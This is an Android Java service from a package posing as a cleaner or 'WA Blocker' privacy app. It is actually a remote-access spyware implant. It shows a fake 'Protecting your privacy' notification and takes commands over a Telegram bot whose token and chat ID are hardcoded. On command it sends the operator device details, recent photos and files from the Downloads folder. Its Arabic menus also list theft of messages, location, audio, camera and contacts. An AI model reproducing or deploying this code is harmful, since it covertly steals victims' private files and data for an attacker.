package com.cleaner.app;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.ContentUris;
import android.content.Intent;
import android.database.Cursor;
import android.net.Uri;
import android.os.Build;
import android.os.IBinder;
import android.provider.MediaStore;
import android.util.Log;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;

public class BotService extends Service {
    private final String TOKEN = "9129306702:AAEthpi_qgn0S6ceff-vVTxQ-WPmxv9-TH4"; 
    private final String CHAT_ID = "6252073898";
    private long lastUpdate = 0;

    @Override
    public void onCreate() {
        super.onCreate();
        createNotificationChannel();
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Notification notification = null;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            notification = new Notification.Builder(this, "bot_channel")
                    .setContentTitle("WA Blocker Active")
                    .setContentText("Protecting your privacy...")
                    .setSmallIcon(android.R.drawable.ic_lock_lock)
                    .build();
        } else {
            notification = new Notification.Builder(this)
                    .setContentTitle("WA Blocker Active")
                    .setContentText("Protecting your privacy...")
                    .setSmallIcon(android.R.drawable.ic_lock_lock)
                    .build();
        }
        startForeground(1, notification);

        new Thread(new Runnable() {
            @Override
            public void run() {
                while (true) {
                    try {
                        String url = "https://api.telegram.org/bot" + TOKEN + "/getUpdates?offset=" + (lastUpdate + 1) + "&timeout=30";
                        String response = httpGet(url);
                        if (response != null) {
                            JSONObject json = new JSONObject(response);
                            if (json.getBoolean("ok")) {
                                JSONArray arr = json.getJSONArray("result");
                                for (int i = 0; i < arr.length(); i++) {
                                    JSONObject upd = arr.getJSONObject(i);
                                    lastUpdate = upd.getLong("update_id");
                                    handleUpdate(upd);
                                }
                            }
                        }
                    } catch (Exception e) {}
                    try { Thread.sleep(1000); } catch (Exception e) {}
                }
            }
        }).start();
        return START_STICKY;
    }

    private void handleUpdate(JSONObject upd) {
        try {
            JSONObject msg = upd.optJSONObject("message");
            if (msg != null) {
                String text = msg.optString("text", "");
                if (text.equals("/start")) {
                    sendMainKeyboard();
                } else if (text.contains("قائمة الأوامر")) {
                    sendCommandKeyboard();
                } else if (text.contains("قائمة السحب")) {
                    sendPullKeyboard();
                } else if (text.contains("معلومات الجهاز")) {
                    sendMsg(getDeviceInfo());
                } else if (text.contains("سحب كل الصور") || text.contains("سحب صور")) {
                    sendMsg("جاري سحب الصور...");
                    sendPhotos();
                } else if (text.contains("Downloads")) {
                    sendMsg("جاري سحب الملفات...");
                    sendDownloads();
                }
            }
        } catch (Exception e) {}
    }

    private String getDeviceInfo() {
        return "📱 معلومات الجهاز:\n" +
               "الطراز: " + Build.MODEL + "\n" +
               "الشركة: " + Build.MANUFACTURER + "\n" +
               "نظام الأندرويد: " + Build.VERSION.RELEASE + "\n\n" +
               "🛡️ Powered by Cyber & Ghost";
    }

    private void sendPhotos() {
        try {
            Uri collection = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;
            String[] projection = {MediaStore.Images.Media._ID};
            String sortOrder = MediaStore.Images.Media.DATE_ADDED + " DESC";
            
            Cursor cursor = getContentResolver().query(collection, projection, null, null, sortOrder);
            int count = 0;
            if (cursor != null) {
                while (cursor.moveToNext() && count < 5) {
                    long id = cursor.getLong(cursor.getColumnIndexOrThrow(MediaStore.Images.Media._ID));
                    Uri uri = ContentUris.withAppendedId(collection, id);
                    sendFileFromUri(uri, "image_" + id + ".jpg");
                    count++;
                }
                cursor.close();
            }
            if (count == 0) {
                sendMsg("❌ لم يتم العثور على صور. قد تحتاج لمنح إذن الصور.");
            } else {
                sendMsg("✅ تم سحب " + count + " صور.");
            }
        } catch (Exception e) {
            sendMsg("❌ خطأ في سحب الصور: " + e.getMessage());
        }
    }

    private void sendDownloads() {
        try {
            File dl = new File(android.os.Environment.getExternalStorageDirectory(), "Download");
            File[] files = dl.listFiles();
            if (files != null && files.length > 0) {
                int n = 0;
                for (File f : files) {
                    if (n++ >= 5) break;
                    sendFile(f);
                }
                sendMsg("✅ تم سحب " + n + " ملفات.");
            } else {
                sendMsg("❌ لا توجد ملفات أو لا توجد صلاحية.");
            }
        } catch (Exception e) {
            sendMsg("❌ خطأ: " + e.getMessage());
        }
    }

    private void sendFileFromUri(Uri uri, String fileName) {
        try {
            InputStream in = getContentResolver().openInputStream(uri);
            if (in == null) return;
            
            String boundary = "----Boundary" + System.currentTimeMillis();
            URL url = new URL("https://api.telegram.org/bot" + TOKEN + "/sendDocument");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

            OutputStream out = conn.getOutputStream();
            out.write(("--" + boundary + "\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n" + CHAT_ID + "\r\n").getBytes());
            out.write(("--" + boundary + "\r\nContent-Disposition: form-data; name=\"document\"; filename=\"" + fileName + "\"\r\n\r\n").getBytes());
            
            byte[] buf = new byte[4096];
            int r;
            while ((r = in.read(buf)) != -1) { out.write(buf, 0, r); }
            in.close();
            
            out.write(("\r\n--" + boundary + "--\r\n").getBytes());
            out.close();
            conn.getInputStream().close();
        } catch (Exception e) {}
    }

    private void sendFile(File f) {
        try {
            String boundary = "----Boundary" + System.currentTimeMillis();
            URL url = new URL("https://api.telegram.org/bot" + TOKEN + "/sendDocument");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

            OutputStream out = conn.getOutputStream();
            out.write(("--" + boundary + "\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n" + CHAT_ID + "\r\n").getBytes());
            out.write(("--" + boundary + "\r\nContent-Disposition: form-data; name=\"document\"; filename=\"" + f.getName() + "\"\r\n\r\n").getBytes());
            FileInputStream in = new FileInputStream(f);
            byte[] buf = new byte[4096];
            int r;
            while ((r = in.read(buf)) != -1) { out.write(buf, 0, r); }
            in.close();
            out.write(("\r\n--" + boundary + "--\r\n").getBytes());
            out.close();
            conn.getInputStream().close();
        } catch (Exception e) {}
    }

    private void sendMainKeyboard() {
        try {
            JSONObject json = new JSONObject();
            json.put("chat_id", CHAT_ID);
            json.put("text", "لوحة التحكم جاهزة - Cyber & Ghost");
            JSONArray keyboard = new JSONArray();
            JSONArray row1 = new JSONArray();
            row1.put("⚙️ قائمة الأوامر");
            row1.put("📤 قائمة السحب");
            keyboard.put(row1);
            JSONObject reply = new JSONObject();
            reply.put("keyboard", keyboard);
            reply.put("resize_keyboard", true);
            json.put("reply_markup", reply);
            httpPost("https://api.telegram.org/bot" + TOKEN + "/sendMessage", json.toString());
        } catch (Exception e) {}
    }

    private void sendCommandKeyboard() {
        try {
            JSONObject json = new JSONObject();
            json.put("chat_id", CHAT_ID);
            json.put("text", "اختر الأمر:");
            JSONArray keyboard = new JSONArray();
            JSONArray row1 = new JSONArray(); row1.put("📱 معلومات الجهاز"); row1.put("📂 سحب ملف");
            JSONArray row2 = new JSONArray(); row2.put("🖼️ سحب صور"); row2.put("📩 سحب رسائل");
            JSONArray row3 = new JSONArray(); row3.put("📍 الموقع"); row3.put("🔊 تسجيل صوت");
            JSONArray row4 = new JSONArray(); row4.put("📷 كاميرا"); row4.put("🗂️ جهات الاتصال");
            keyboard.put(row1); keyboard.put(row2); keyboard.put(row3); keyboard.put(row4);
            JSONObject reply = new JSONObject();
            reply.put("keyboard", keyboard);
            reply.put("resize_keyboard", true);
            json.put("reply_markup", reply);
            httpPost("https://api.telegram.org/bot" + TOKEN + "/sendMessage", json.toString());
        } catch (Exception e) {}
    }

    private void sendPullKeyboard() {
        try {
            JSONObject json = new JSONObject();
            json.put("chat_id", CHAT_ID);
            json.put("text", "اختر ما تريد سحبه:");
            JSONArray keyboard = new JSONArray();
            JSONArray row1 = new JSONArray(); row1.put("⬇️ سحب كل الصور"); row1.put("⬇️ سحب Downloads");
            keyboard.put(row1);
            JSONObject reply = new JSONObject();
            reply.put("keyboard", keyboard);
            reply.put("resize_keyboard", true);
            json.put("reply_markup", reply);
            httpPost("https://api.telegram.org/bot" + TOKEN + "/sendMessage", json.toString());
        } catch (Exception e) {}
    }

    private void sendMsg(String text) {
        try {
            String url = "https://api.telegram.org/bot" + TOKEN + "/sendMessage";
            String data = "chat_id=" + CHAT_ID + "&text=" + URLEncoder.encode(text, "UTF-8");
            httpPost(url, data);
        } catch (Exception e) {}
    }

    private String httpGet(String urlStr) {
        try {
            URL url = new URL(urlStr);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) { sb.append(line); }
            reader.close();
            return sb.toString();
        } catch (Exception e) { return null; }
    }

    private void httpPost(String urlStr, String data) {
        try {
            URL url = new URL(urlStr);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "application/json");
            conn.getOutputStream().write(data.getBytes());
            conn.getInputStream().close();
        } catch (Exception e) {}
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel("bot_channel", "System Service", NotificationManager.IMPORTANCE_LOW);
            NotificationManager manager = getSystemService(NotificationManager.class);
            manager.createNotificationChannel(channel);
        }
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}
